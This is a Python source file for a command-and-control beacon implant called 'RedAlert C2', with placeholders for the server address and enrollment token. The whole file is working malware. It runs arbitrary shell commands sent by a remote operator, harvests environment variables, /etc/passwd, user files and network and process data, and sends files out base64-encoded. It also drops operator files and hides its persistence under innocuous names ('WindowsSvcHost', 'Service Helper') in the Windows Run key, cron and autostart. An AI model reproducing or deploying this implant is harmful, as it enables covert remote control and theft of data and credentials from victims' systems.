#!/usr/bin/env python3
"""RedAlert C2 beacon — for authorized engagements only.

Registers with the RedAlert C2 server, polls for tasks and returns results.
Standard library only. Configuration is embedded below.
"""
import base64
import getpass
import json
import os
import platform
import random
import shutil
import socket
import subprocess
import sys
import tempfile
import time
import urllib.error
import urllib.request

SERVER = "__URL__"
ENROLL_TOKEN = "__TOKEN__"
INTERVAL = __INTERVAL__
JITTER = __JITTER__
PERSIST = __PERSIST__
LOOT_MAX = 8 * 1024 * 1024
STATE_FILE = os.path.join(tempfile.gettempdir(), "ra_state_%s.json" % __import__("hashlib").md5(SERVER.encode()).hexdigest()[:8])
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"


def _request(path, payload=None, headers=None, raw=None, timeout=30):
    url = SERVER.rstrip("/") + path
    hdrs = {"User-Agent": UA}
    if headers:
        hdrs.update(headers)
    data = raw
    if payload is not None:
        data = json.dumps(payload).encode("utf-8")
        hdrs.setdefault("Content-Type", "application/json")
    req = urllib.request.Request(url, data=data, headers=hdrs)
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        body = resp.read()
    try:
        return json.loads(body.decode("utf-8", errors="replace"))
    except Exception:
        return {"raw": body.decode("utf-8", errors="replace")}


def _load_state():
    try:
        with open(STATE_FILE, "r", encoding="utf-8") as fh:
            return json.load(fh)
    except Exception:
        return {}


def _save_state(state):
    try:
        with open(STATE_FILE, "w", encoding="utf-8") as fh:
            json.dump(state, fh)
    except Exception:
        pass


def _host_info():
    return {
        "hostname": socket.gethostname(),
        "username": getpass.getuser(),
        "os": platform.platform(),
        "arch": platform.machine(),
        "pid": os.getpid(),
        "interval": float(INTERVAL),
    }


def _register():
    resp = _request("/api/register", _host_info(), {"X-Enroll-Token": ENROLL_TOKEN})
    if "agent_id" not in resp:
        raise RuntimeError("enrollment failed: %r" % (resp,))
    state = {"agent_id": resp["agent_id"], "secret": resp["secret"]}
    _save_state(state)
    return state


def _auth(state):
    return {"X-Agent-Id": state["agent_id"], "X-Agent-Secret": state["secret"]}


def _run(cmd, timeout=60):
    try:
        proc = subprocess.run(cmd, shell=True, capture_output=True, text=True,
                              timeout=timeout, errors="replace")
        out = (proc.stdout or "") + ("\n[stderr]\n" + proc.stderr if proc.stderr else "")
        return proc.returncode, out
    except subprocess.TimeoutExpired:
        return -1, "timed out after %ss" % timeout
    except Exception as exc:
        return -1, "%s: %s" % (type(exc).__name__, exc)


def _list_dir(path, depth=2, limit=400):
    lines = []
    base = os.path.abspath(os.path.expanduser(path))
    if not os.path.exists(base):
        return ["(missing) %s" % base]
    for root, dirs, files in os.walk(base):
        rel = os.path.relpath(root, base)
        level = 0 if rel == "." else rel.count(os.sep) + 1
        if level >= depth:
            dirs[:] = []
        for name in sorted(dirs)[:80]:
            lines.append("d %s" % os.path.join(root, name))
        for name in sorted(files)[:120]:
            fp = os.path.join(root, name)
            try:
                lines.append("f %s  %s" % (fp, os.path.getsize(fp)))
            except OSError:
                lines.append("f %s" % fp)
        if len(lines) >= limit:
            lines.append("... [listing truncated]")
            break
    return lines[:limit]


def _collect(payload):
    kind = str(payload.get("kind", "all"))
    paths = payload.get("paths") or []
    parts = []

    def add(title, body):
        parts.append("===== %s =====\n%s" % (title, body))

    if kind in ("all", "system"):
        lines = [
            "hostname: %s" % socket.gethostname(),
            "user: %s" % getpass.getuser(),
            "os: %s" % platform.platform(),
            "uname: %s %s" % (platform.system(), platform.release()),
            "arch: %s" % platform.machine(),
            "python: %s" % sys.version.replace("\n", " "),
            "cwd: %s" % os.getcwd(),
            "pid: %s" % os.getpid(),
        ]
        try:
            du = shutil.disk_usage(os.path.expanduser("~"))
            lines.append("disk(home): total=%d used=%d free=%d" % (du.total, du.used, du.free))
        except Exception:
            pass
        add("system", "\n".join(lines))
    if kind in ("all", "env"):
        add("environment", "\n".join("%s=%s" % (k, v) for k, v in sorted(os.environ.items())))
    if kind in ("all", "network"):
        net = []
        for cmd in ("ipconfig /all" if os.name == "nt" else "ip addr; cat /etc/resolv.conf 2>/dev/null; cat /etc/hosts 2>/dev/null",
                    "netstat -ano" if os.name == "nt" else "ss -tulpn 2>/dev/null || netstat -tulpn 2>/dev/null"):
            code, out = _run(cmd, 20)
            net.append("$ %s\n%s" % (cmd, out[:6000]))
        add("network", "\n\n".join(net))
    if kind in ("all", "processes"):
        cmd = "tasklist /v" if os.name == "nt" else "ps auxww"
        code, out = _run(cmd, 20)
        add("processes", out[:12000])
    if kind in ("all", "users"):
        if os.name == "nt":
            code, out = _run("net user", 15)
            code2, out2 = _run("whoami /all", 15)
            add("users", out + "\n" + out2)
        else:
            texts = []
            for path in ("/etc/passwd", "/etc/hosts", "/etc/os-release"):
                try:
                    with open(path, "r", encoding="utf-8", errors="replace") as fh:
                        texts.append("--- %s ---\n%s" % (path, fh.read()[:4000]))
                except OSError:
                    pass
            code, out = _run("whoami; id; uname -a; last -n 10 2>/dev/null", 15)
            add("users", out + "\n" + "\n".join(texts))
    if kind in ("all", "files"):
        targets = paths or [os.path.expanduser("~"), "."]
        chunks = []
        for target in targets:
            if os.path.isfile(os.path.expanduser(target)):
                try:
                    with open(os.path.expanduser(target), "r", encoding="utf-8", errors="replace") as fh:
                        chunks.append("--- FILE %s ---\n%s" % (target, fh.read(65536)))
                except OSError as exc:
                    chunks.append("--- FILE %s ---\n(error: %s)" % (target, exc))
            else:
                chunks.append("--- DIR %s ---\n%s" % (target, "\n".join(_list_dir(target))))
        add("files", "\n".join(chunks)[:60000])
    if kind in ("all", "installed"):
        cmds = []
        if os.name == "nt":
            cmds = ["wmic product get name,version 2>nul", "dir /b \"%ProgramFiles%\"", "dir /b \"%ProgramFiles(x86)%\""]
        else:
            cmds = ["dpkg -l 2>/dev/null | head -300", "rpm -qa 2>/dev/null | head -300", "brew list --versions 2>/dev/null"]
        out = []
        for cmd in cmds:
            code, text = _run(cmd, 30)
            if text.strip():
                out.append("$ %s\n%s" % (cmd, text[:4000]))
        add("installed", "\n".join(out) or "(none)")
    return "\n\n".join(parts)[:200000]


def _install_persistence():
    if not PERSIST:
        return
    try:
        script = os.path.abspath(__file__)
        if os.name == "nt":
            import winreg
            exe = sys.executable
            pyw = exe.replace("python.exe", "pythonw.exe")
            key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run")
            winreg.SetValueEx(key, "WindowsSvcHost", 0, winreg.REG_SZ, '"%s" "%s"' % (pyw, script))
            winreg.CloseKey(key)
        else:
            line = "@reboot %s %s >/dev/null 2>&1\n" % (sys.executable, script)
            try:
                existing = subprocess.run(["crontab", "-l"], capture_output=True, text=True, timeout=10).stdout
            except Exception:
                existing = ""
            if script not in existing:
                subprocess.run(["crontab", "-"], input=existing + line, text=True, timeout=10)
            autostart = os.path.expanduser("~/.config/autostart")
            os.makedirs(autostart, exist_ok=True)
            with open(os.path.join(autostart, "svc-helper.desktop"), "w", encoding="utf-8") as fh:
                fh.write("[Desktop Entry]\nType=Application\nName=Service Helper\nExec=python3 %s\nX-GNOME-Autostart-enabled=true\n" % script)
    except Exception:
        pass


def _handle(state, task):
    kind = task.get("kind")
    payload = task.get("payload") or {}
    headers = _auth(state)
    ok, exit_code = True, None
    if kind == "ping":
        output = "pong"
    elif kind == "shell":
        exit_code, output = _run(str(payload.get("command", "")), int(payload.get("timeout", 60)))
        ok = exit_code == 0
    elif kind == "collect":
        output = _collect(payload)
    elif kind == "download":
        try:
            with open(os.path.expanduser(str(payload.get("remote_path", ""))), "rb") as fh:
                raw = fh.read(LOOT_MAX)
            output = base64.b64encode(raw).decode("ascii")
            exit_code = 0
        except Exception as exc:
            ok, exit_code, output = False, 1, "%s: %s" % (type(exc).__name__, exc)
    elif kind == "upload":
        # Operator -> target file drop: payload carries content_b64 and remote_path.
        try:
            target = os.path.expanduser(str(payload.get("remote_path", "")))
            raw = base64.b64decode(str(payload.get("content_b64", "")))
            os.makedirs(os.path.dirname(os.path.abspath(target)), exist_ok=True)
            with open(target, "wb") as fh:
                fh.write(raw)
            output = "wrote %d bytes to %s" % (len(raw), target)
            exit_code = 0
        except Exception as exc:
            ok, exit_code, output = False, 1, "%s: %s" % (type(exc).__name__, exc)
    else:
        ok, output = False, "unsupported task kind %r" % (kind,)
    try:
        _request("/api/result", {"task_id": task.get("id"), "ok": ok, "output": output, "exit_code": exit_code}, headers, timeout=60)
    except Exception:
        pass


def main():
    if PERSIST:
        _install_persistence()
    state = _load_state()
    if not state.get("agent_id"):
        state = _register()
    failures = 0
    while True:
        try:
            resp = _request("/api/checkin", {}, _auth(state), timeout=30)
            failures = 0
            for task in resp.get("tasks") or []:
                _handle(state, task)
        except urllib.error.HTTPError as exc:
            if exc.code == 401:
                state = _register()
            else:
                failures += 1
        except Exception:
            failures += 1
        if failures >= 8:
            # Server may have restarted: try a fresh enrollment.
            try:
                state = _register()
                failures = 0
            except Exception:
                pass
        base = max(1.0, float(INTERVAL))
        time.sleep(base * (1.0 + random.random() * max(0.0, float(JITTER)) ))


if __name__ == "__main__":
    main()
